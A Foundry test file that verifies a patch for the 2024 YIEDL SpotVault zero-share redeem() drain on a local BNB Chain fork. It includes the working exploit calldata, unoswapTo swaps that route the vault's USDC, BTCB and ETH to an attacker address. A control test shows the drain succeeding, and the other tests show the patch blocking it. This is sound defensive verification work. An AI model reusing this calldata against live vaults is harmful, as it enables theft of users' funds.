// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the YIEDL SpotVault (Apr 2024) zero-share redeem() drain.
//
// The fix (patch/fix.diff): redeem() snapshots every portfolio balance before running the
// caller-supplied 1inch calldata and, after the swap loop, requires each balance to have
// dropped by at most `balance * sharesToRedeem / totalSupply` (revert "r1"). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/SpotVault.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-YIEDL_exp --match-path test/YIEDL_patch.sol -vv

interface ISpotVault {
    function redeem(
        uint256 sharesToRedeem,
        address receivingAsset,
        uint256 minTokensToReceive,
        bytes[] calldata dataList,
        bool useDiscount
    ) external returns (uint256 tokensToReturn);
    function getAllocations()
        external
        view
        returns (uint256 aumInUsd, address[] memory assets, uint256[] memory prices, uint256[] memory usdValues);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function feeAsset() external view returns (address);
    function feeRecipient() external view returns (address);
    function feePercentages(uint8) external view returns (uint256);
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}

contract YIEDLPatchTest is Test {
    using stdStorage for StdStorage;

    ISpotVault constant VAULT = ISpotVault(0x4eDda16AB4f4cc46b160aBC42763BA63885862a4);
    IERC20Like constant USDC = IERC20Like(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d);
    IERC20Like constant BTCB = IERC20Like(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
    IERC20Like constant BETH = IERC20Like(0x2170Ed0880ac9A755fd29B2688956BD959F933F8);
    IERC20Like constant BUSD = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    string constant PATCHED_RUNTIME = "patch/runtime/0x4edda16ab4f4cc46b160abc42763ba63885862a4.hex";

    // 1inch unoswapTo pool words from test/YIEDL_exp.sol (USDC/WBNB, BTCB/WBNB, ETH/WBNB pairs,
    // with the "unwrap WBNB" flag set).
    uint256 constant USDC_POOL =
        28_948_022_309_329_048_857_350_594_136_651_893_637_891_169_795_467_361_725_136_627_244_723_734_772_827;
    uint256 constant BTCB_POOL =
        28_948_022_309_329_048_857_350_594_135_968_575_911_172_281_388_296_638_049_447_197_314_275_709_206_658;
    uint256 constant BETH_POOL =
        28_948_022_309_329_048_857_350_594_136_076_890_004_755_093_450_729_657_598_371_073_172_666_212_569_020;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 38_126_753);
        vm.label(address(VAULT), "SpotVault");
    }

    function _applyPatch() internal {
        vm.etch(address(VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _unoswapTo(address recipient, address token, uint256 amount, uint256 pool)
        internal
        pure
        returns (bytes memory)
    {
        uint256[] memory pools = new uint256[](1);
        pools[0] = pool;
        return abi.encodeWithSignature(
            "unoswapTo(address,address,uint256,uint256,uint256[])", recipient, token, amount, 0, pools
        );
    }

    /// The exact dataList of the DeFiHackLabs PoC (test/YIEDL_exp.sol).
    function _attackDataList() internal pure returns (bytes[] memory dataList) {
        dataList = new bytes[](11);
        dataList[0] = _unoswapTo(ATTACKER, address(USDC), 2_331_516_232_778_274_153_239, USDC_POOL);
        dataList[1] = _unoswapTo(ATTACKER, address(BTCB), 16_071_737_934_381_556, BTCB_POOL);
        dataList[2] = _unoswapTo(ATTACKER, address(BETH), 256_895_663_903_293_078, BETH_POOL);
        for (uint256 i = 3; i < 11; i++) {
            dataList[i] = new bytes(0);
        }
    }

    struct Snap {
        uint256 attackerBnb;
        uint256 usdc;
        uint256 btcb;
        uint256 beth;
    }

    function _snap() internal view returns (Snap memory s) {
        s.attackerBnb = ATTACKER.balance;
        s.usdc = USDC.balanceOf(address(VAULT));
        s.btcb = BTCB.balanceOf(address(VAULT));
        s.beth = BETH.balanceOf(address(VAULT));
    }

    /// Control: on the original code the 20 zero-share redeems drain the vault.
    function test_vulnerable_zeroShareRedeemDrainsVault() public {
        bytes[] memory dataList = _attackDataList();
        Snap memory b = _snap();
        for (uint256 i = 0; i < 20; i++) {
            VAULT.redeem(0, address(BUSD), 0, dataList, false);
        }
        Snap memory a = _snap();
        emit log_named_decimal_uint("vulnerable: attacker BNB profit", a.attackerBnb - b.attackerBnb, 18);
        emit log_named_decimal_uint("vulnerable: vault USDC lost", b.usdc - a.usdc, 18);
        emit log_named_decimal_uint("vulnerable: vault BTCB lost", b.btcb - a.btcb, 18);
        emit log_named_decimal_uint("vulnerable: vault ETH lost", b.beth - a.beth, 18);
        assertEq(a.attackerBnb - b.attackerBnb, 127_484_737_744_912_132_407, "attacker drains ~127.48 BNB");
    }

    /// The same attack against the patched vault: every call reverts with r1, nothing leaves the vault.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        bytes[] memory dataList = _attackDataList();
        Snap memory b = _snap();
        for (uint256 i = 0; i < 20; i++) {
            vm.expectRevert(bytes("r1"));
            VAULT.redeem(0, address(BUSD), 0, dataList, false);
        }
        Snap memory a = _snap();
        emit log_named_decimal_uint("patched: attacker BNB profit", a.attackerBnb - b.attackerBnb, 18);
        emit log_named_decimal_uint("patched: vault USDC", a.usdc, 18);
        emit log_named_decimal_uint("patched: vault BTCB", a.btcb, 18);
        emit log_named_decimal_uint("patched: vault ETH", a.beth, 18);
        assertEq(a.attackerBnb, b.attackerBnb, "attacker gets no BNB");
        assertEq(a.usdc, b.usdc, "vault keeps its USDC");
        assertEq(a.btcb, b.btcb, "vault keeps its BTCB");
        assertEq(a.beth, b.beth, "vault keeps its ETH");
    }

    /// Gives `user` 0.1% of the supply in vault shares (test-only mint).
    /// The offline snapshot (anvil_state.json) only holds the storage the attack touched, so
    /// the fee settings an honest redeem also reads are empty here (feeAsset = 0, no code at
    /// the Pancake fee router). Set the fee to be taken in BUSD, the receiving asset, so the
    /// 0.5% redeem fee is paid without the fee swap.
    function _shareholder() internal returns (address user, uint256 shares) {
        user = makeAddr("shareholder");
        shares = VAULT.totalSupply() / 1000;
        deal(address(VAULT), user, shares, true);
        stdstore.enable_packed_slots().target(address(VAULT)).sig("feeAsset()").checked_write(address(BUSD));
        stdstore.target(address(VAULT)).sig("feeRecipient()").checked_write(makeAddr("feeRecipient"));
    }

    /// The patched redeem() still serves an honest holder whose swap spends exactly its share
    /// of an asset (USDC here, converted into BNB that stays in the vault).
    function test_patched_honestRedeemWithinShareWorks() public {
        _applyPatch();
        (address user, uint256 shares) = _shareholder();
        uint256 supply = VAULT.totalSupply();
        uint256 usdcBefore = USDC.balanceOf(address(VAULT));
        uint256 busdBefore = BUSD.balanceOf(address(VAULT));
        uint256 usdcShare = usdcBefore * shares / supply;

        bytes[] memory dataList = new bytes[](11);
        for (uint256 i = 0; i < 11; i++) {
            dataList[i] = new bytes(0);
        }
        dataList[10] = _unoswapTo(address(VAULT), address(USDC), usdcShare, USDC_POOL); // USDC is asset #10

        vm.prank(user);
        uint256 got = VAULT.redeem(shares, address(BUSD), 0, dataList, false);

        emit log_named_decimal_uint("honest: shares redeemed", shares, 18);
        emit log_named_decimal_uint("honest: BUSD received", got, 18);
        emit log_named_decimal_uint("honest: USDC swapped (its pro-rata share)", usdcShare, 18);
        assertEq(VAULT.balanceOf(user), 0, "shares burned");
        assertEq(BUSD.balanceOf(user), got, "BUSD paid out");
        uint256 proRataBusd = busdBefore * shares / supply;
        uint256 fee = proRataBusd * VAULT.feePercentages(1) / 1e18; // FeeType.REDEEM = 0.5%
        emit log_named_decimal_uint("honest: redeem fee (BUSD)", fee, 18);
        assertEq(got, proRataBusd - fee, "pro-rata BUSD minus the redeem fee");
        assertEq(BUSD.balanceOf(VAULT.feeRecipient()), fee, "fee paid");
        assertEq(USDC.balanceOf(address(VAULT)), usdcBefore - usdcShare, "exactly the share of USDC was swapped");
    }

    /// One wei more than the redeemer's share of an asset is rejected, even when the swap pays the vault.
    function test_patched_swapAboveShareReverts() public {
        _applyPatch();
        (address user, uint256 shares) = _shareholder();
        uint256 usdcShare = USDC.balanceOf(address(VAULT)) * shares / VAULT.totalSupply();

        bytes[] memory dataList = new bytes[](11);
        for (uint256 i = 0; i < 11; i++) {
            dataList[i] = new bytes(0);
        }
        dataList[10] = _unoswapTo(address(VAULT), address(USDC), usdcShare + 1, USDC_POOL);

        vm.prank(user);
        vm.expectRevert(bytes("r1"));
        VAULT.redeem(shares, address(BUSD), 0, dataList, false);
        assertEq(VAULT.balanceOf(user), shares, "nothing burned");
    }
}
